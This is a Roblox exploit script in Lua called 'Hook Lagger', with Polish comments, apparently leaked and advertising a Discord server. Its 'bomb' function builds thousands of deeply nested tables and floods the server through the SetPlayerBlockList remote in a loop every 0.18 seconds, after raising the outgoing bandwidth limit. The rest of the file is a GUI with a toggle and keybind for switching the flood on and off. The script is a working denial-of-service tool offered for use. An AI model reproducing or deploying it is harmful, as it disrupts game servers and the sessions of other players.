--HOOK LAGGER NEW
--discord.gg/kastorhub
--LEKAD BY FRNK33.

local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local CoreGui = game:GetService("CoreGui")
local HttpService = game:GetService("HttpService")

local player = Players.LocalPlayer
local ConfigFile = "HookLaggerUltra.json"

-- ============================================
-- KONFIGURACJA
-- ============================================
local keybind = Enum.KeyCode.M
local listeningForInput = false
local laggerActive = false
local lagThread = nil
local isMinimized = false

-- ULTRA POWER = 90
local ULTRA_POWER = 90

-- ============================================
-- ZAPIS / ODCZYT
-- ============================================
local function SaveConfig()
    local data = {
        Keybind = keybind.Name,
        Minimized = isMinimized
    }
    pcall(function() 
        if writefile then
            writefile(ConfigFile, HttpService:JSONEncode(data)) 
        end
    end)
end

local function LoadConfig()
    if pcall(isfile, ConfigFile) and isfile(ConfigFile) then
        pcall(function()
            local data = HttpService:JSONDecode(readfile(ConfigFile))
            if data.Keybind then
                local key = Enum.KeyCode[data.Keybind]
                if key then keybind = key end
            end
            isMinimized = data.Minimized or false
        end)
    end
end
LoadConfig()

-- ============================================
-- LAG ENGINE (ULTRA MODE - POWER 90)
-- ============================================
local function bomb()
    local main, spam = {}, {{}}
    local z = spam[1]
    for i = 1, 25 do 
        local t = {} 
        table.insert(z, t) 
        z = t 
    end
    local max = math.min(12000, ULTRA_POWER * 50)
    for i = 1, max do 
        table.insert(main, spam) 
    end
    pcall(function() 
        game:GetService("RobloxReplicatedStorage").SetPlayerBlockList:FireServer(main) 
    end)
end

local function toggleLagger()
    laggerActive = not laggerActive
    
    if laggerActive then
        if lagThread then task.cancel(lagThread) end
        lagThread = task.spawn(function()
            while laggerActive do
                pcall(function() 
                    game:GetService("NetworkClient"):SetOutgoingKBPSLimit(80000) 
                end)
                bomb()
                task.wait(0.18)
            end
        end)
    else
        if lagThread then task.cancel(lagThread); lagThread = nil end
    end
    
    updateUI()
end

-- ============================================
-- TWORZENIE GUI
-- ============================================
-- Usuń stare GUI
if CoreGui:FindFirstChild("HookLaggerUltra") then 
    CoreGui.HookLaggerUltra:Destroy() 
end

local screenGui = Instance.new("ScreenGui")
screenGui.Name = "HookLaggerUltra"
screenGui.ResetOnSpawn = false
screenGui.Parent = CoreGui

-- GŁÓWNE OKNO
local MainFrame = Instance.new("Frame")
MainFrame.Name = "MainFrame"
MainFrame.Active = true
MainFrame.Position = UDim2.new(0.5, -150, 0.5, -75)
MainFrame.Size = UDim2.new(0, 300, 0, 150)
MainFrame.BackgroundColor3 = Color3.fromRGB(15, 15, 17)
MainFrame.BorderSizePixel = 0
MainFrame.Parent = screenGui
MainFrame.ClipsDescendants = true

local MainCorner = Instance.new("UICorner")
MainCorner.CornerRadius = UDim.new(0, 10)
MainCorner.Parent = MainFrame

-- TITLE BAR
local TitleBar = Instance.new("Frame")
TitleBar.Name = "TitleBar"
TitleBar.Size = UDim2.new(1, 0, 0, 40)
TitleBar.BackgroundTransparency = 1
TitleBar.Parent = MainFrame

-- NAPIS "HOOK LAGGER" NA GÓRZE
local TitleLabel = Instance.new("TextLabel")
TitleLabel.Name = "TitleLabel"
TitleLabel.Position = UDim2.new(0, 15, 0, 0)
TitleLabel.Size = UDim2.new(1, -60, 1, 0)
TitleLabel.BackgroundTransparency = 1
TitleLabel.Text = "HOOK LAGGER"
TitleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
TitleLabel.TextSize = 14
TitleLabel.Font = Enum.Font.GothamBold
TitleLabel.TextXAlignment = Enum.TextXAlignment.Left
TitleLabel.Parent = TitleBar

-- Przycisk Zamknij
local CloseBtn = Instance.new("TextButton")
CloseBtn.Name = "CloseBtn"
CloseBtn.Position = UDim2.new(1, -25, 0, 10)
CloseBtn.Size = UDim2.new(0, 20, 0, 20)
CloseBtn.BackgroundTransparency = 1
CloseBtn.Text = "x"
CloseBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
CloseBtn.TextSize = 20
CloseBtn.Font = Enum.Font.GothamBold
CloseBtn.Parent = TitleBar
CloseBtn.MouseButton1Click:Connect(function()
    MainFrame.Visible = false
end)

-- Przycisk Minimize
local MinBtn = Instance.new("TextButton")
MinBtn.Name = "MinBtn"
MinBtn.Position = UDim2.new(1, -50, 0, 10)
MinBtn.Size = UDim2.new(0, 20, 0, 20)
MinBtn.BackgroundTransparency = 1
MinBtn.Text = "-"
MinBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
MinBtn.TextSize = 20
MinBtn.Font = Enum.Font.GothamBold
MinBtn.Parent = TitleBar
MinBtn.MouseButton1Click:Connect(function()
    isMinimized = not isMinimized
    if isMinimized then
        MainFrame.Size = UDim2.new(0, 300, 0, 44)
        MinBtn.Text = "+"
    else
        MainFrame.Size = UDim2.new(0, 300, 0, 150)
        MinBtn.Text = "-"
    end
    SaveConfig()
end)

-- Panel główny
local Panel = Instance.new("Frame")
Panel.Name = "Panel"
Panel.Position = UDim2.new(0.05, 0, 0, 45)
Panel.Size = UDim2.new(0.9, 0, 0, 50)
Panel.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
Panel.Parent = MainFrame

local PanelCorner = Instance.new("UICorner")
PanelCorner.CornerRadius = UDim.new(0, 6)
PanelCorner.Parent = Panel

-- Przycisk Lagger (V) - TERAZ Z KEYBINDEM
local LaggerBtn = Instance.new("TextButton")
LaggerBtn.Name = "LaggerBtn"
LaggerBtn.Position = UDim2.new(0, 8, 0.5, -17)
LaggerBtn.Size = UDim2.new(0, 35, 0, 35)
LaggerBtn.BackgroundColor3 = Color3.fromRGB(35, 35, 40)
LaggerBtn.Text = keybind.Name
LaggerBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
LaggerBtn.TextSize = 12
LaggerBtn.Font = Enum.Font.GothamBold
LaggerBtn.Parent = Panel

local LaggerCorner = Instance.new("UICorner")
LaggerCorner.CornerRadius = UDim.new(0, 4)
LaggerCorner.Parent = LaggerBtn

-- Status Label
local StatusLabel = Instance.new("TextLabel")
StatusLabel.Name = "StatusLabel"
StatusLabel.Position = UDim2.new(0, 55, 0, 0)
StatusLabel.Size = UDim2.new(0.5, 0, 1, 0)
StatusLabel.BackgroundTransparency = 1
StatusLabel.Text = "LAGGER: OFF"
StatusLabel.TextColor3 = Color3.fromRGB(255, 70, 70)
StatusLabel.TextSize = 14
StatusLabel.Font = Enum.Font.GothamBold
StatusLabel.TextXAlignment = Enum.TextXAlignment.Left
StatusLabel.Parent = Panel

-- SWITCH
local SwitchBg = Instance.new("Frame")
SwitchBg.Name = "SwitchBg"
SwitchBg.Position = UDim2.new(1, -50, 0.5, -10)
SwitchBg.Size = UDim2.new(0, 44, 0, 20)
SwitchBg.BackgroundColor3 = Color3.fromRGB(40, 40, 45)
SwitchBg.Parent = Panel

local SwitchCorner = Instance.new("UICorner")
SwitchCorner.CornerRadius = UDim.new(1, 0)
SwitchCorner.Parent = SwitchBg

local SwitchBall = Instance.new("Frame")
SwitchBall.Name = "SwitchBall"
SwitchBall.Position = UDim2.new(0, 2, 0.5, -8)
SwitchBall.Size = UDim2.new(0, 16, 0, 16)
SwitchBall.BackgroundColor3 = Color3.fromRGB(255, 80, 80)
SwitchBall.Parent = SwitchBg

local BallCorner = Instance.new("UICorner")
BallCorner.CornerRadius = UDim.new(1, 0)
BallCorner.Parent = SwitchBall

local SwitchBtn = Instance.new("TextButton")
SwitchBtn.Name = "SwitchBtn"
SwitchBtn.Size = UDim2.new(1, 0, 1, 0)
SwitchBtn.BackgroundTransparency = 1
SwitchBtn.Text = ""
SwitchBtn.Parent = SwitchBg
SwitchBtn.MouseButton1Click:Connect(toggleLagger)

-- ============================================
-- NAPIS "ULTRA MODE - POWER 90" USUNIĘTY
-- ============================================

-- ============================================
-- UPDATE UI
-- ============================================
function updateUI()
    if laggerActive then
        StatusLabel.Text = "LAGGER: ON"
        StatusLabel.TextColor3 = Color3.fromRGB(0, 255, 0)
        SwitchBall.BackgroundColor3 = Color3.fromRGB(0, 255, 0)
        SwitchBall.Position = UDim2.new(1, -18, 0.5, -8)
        LaggerBtn.BackgroundColor3 = Color3.fromRGB(60, 180, 60)
    else
        StatusLabel.Text = "LAGGER: OFF"
        StatusLabel.TextColor3 = Color3.fromRGB(255, 70, 70)
        SwitchBall.BackgroundColor3 = Color3.fromRGB(255, 80, 80)
        SwitchBall.Position = UDim2.new(0, 2, 0.5, -8)
        LaggerBtn.BackgroundColor3 = Color3.fromRGB(35, 35, 40)
    end
end

-- ============================================
-- KEYBIND INPUT - Kliknięcie na przycisk z literą
-- ============================================
LaggerBtn.MouseButton1Click:Connect(function()
    if listeningForInput then return end
    listeningForInput = true
    LaggerBtn.Text = "..."
    LaggerBtn.BackgroundColor3 = Color3.fromRGB(200, 50, 50)
end)

-- ============================================
-- DRAGGING
-- ============================================
local isDragging = false
local dragStart = nil
local startPos = nil

TitleBar.InputBegan:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1 then
        isDragging = true
        dragStart = input.Position
        startPos = MainFrame.Position
    end
end)

UserInputService.InputChanged:Connect(function(input)
    if not isDragging then return end
    if input.UserInputType == Enum.UserInputType.MouseMovement then
        local delta = input.Position - dragStart
        MainFrame.Position = UDim2.new(
            startPos.X.Scale, 
            startPos.X.Offset + delta.X,
            startPos.Y.Scale, 
            startPos.Y.Offset + delta.Y
        )
    end
end)

UserInputService.InputEnded:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1 then
        isDragging = false
    end
end)

-- ============================================
-- KEYBIND INPUT - Naciśnięcie klawisza
-- ============================================
UserInputService.InputBegan:Connect(function(input, gameProcessed)
    if gameProcessed then return end
    
    -- Jeśli nasłuchujemy na nowy klawisz
    if listeningForInput then
        if input.KeyCode ~= Enum.KeyCode.Unknown then
            keybind = input.KeyCode
            LaggerBtn.Text = input.KeyCode.Name
            listeningForInput = false
            LaggerBtn.BackgroundColor3 = Color3.fromRGB(35, 35, 40)
            SaveConfig()
        end
        return
    end
    
    -- Normalne sterowanie
    if input.KeyCode == keybind then
        toggleLagger()
    end
end)

-- ============================================
-- ODTWARZANIE PO RESPAWNIE
-- ============================================
player.CharacterAdded:Connect(function()
    task.wait(1)
    if laggerActive then
        toggleLagger()
        task.wait(0.1)
        toggleLagger()
    end
end)

-- ============================================
-- START
-- ============================================
updateUI()

if isMinimized then
    MainFrame.Size = UDim2.new(0, 300, 0, 44)
    MinBtn.Text = "+"
end
print("HOOK LAGGER NEW")
print("LEKAD BY FRNK33.")
print("discord.gg/kastorhub")